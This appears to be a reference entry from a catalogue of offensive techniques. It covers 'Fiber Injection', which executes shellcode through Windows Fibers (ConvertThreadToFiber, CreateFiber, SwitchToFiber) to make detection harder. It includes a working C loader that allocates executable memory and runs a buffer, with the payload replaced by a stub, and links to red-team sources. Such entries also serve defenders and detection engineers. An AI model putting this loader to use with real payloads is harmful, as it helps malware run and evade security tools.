# Fiber Injection

## Summary
This technique executes shellcode by leveraging Windows Fibers for indirect execution flow control. Unlike traditional shellcode execution techniques that rely on CreateThread or direct function pointers, this method utilizes ConvertThreadToFiber, CreateFiber, and SwitchToFiber to execute shellcode in a fiber's context. This allows execution within an existing thread, making detection more challenging.

## Examples
### Shellcode Execution through Fibers, ired.team
Basic example with corrected comments and the shellcode buffer swapped for a stub.
```c
#include <Windows.h>

int main()
{
	//convert main thread to fiber
	PVOID mainFiber = ConvertThreadToFiber(NULL);

 	unsigned char shellcode[] = "\xcc\xcc\xcc";

	PVOID shellcodeLocation = VirtualAlloc(0, sizeof shellcode, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
	memcpy(shellcodeLocation, shellcode, sizeof shellcode);

	//	create a fiber that will execute the shellcode
	PVOID shellcodeFiber = CreateFiber(NULL, (LPFIBER_START_ROUTINE)shellcodeLocation, NULL);
	
	// manually schedule the fiber that will execute our shellcode
	SwitchToFiber(shellcodeFiber);

	return 0;
}
```
Source: [Shellcode Execution through Fibers, ired.team](https://www.ired.team/offensive-security/code-injection-process-injection/executing-shellcode-with-createfiber)


## References
* [Shellcode Execution through Fibers, ired.team](https://www.ired.team/offensive-security/code-injection-process-injection/executing-shellcode-with-createfiber)
* [Fibers Shellcode Execution, infiltr8](https://infiltr8.io/redbook/redteam/weapon/code-and-process-injection/fibers-shellcode-execution/)
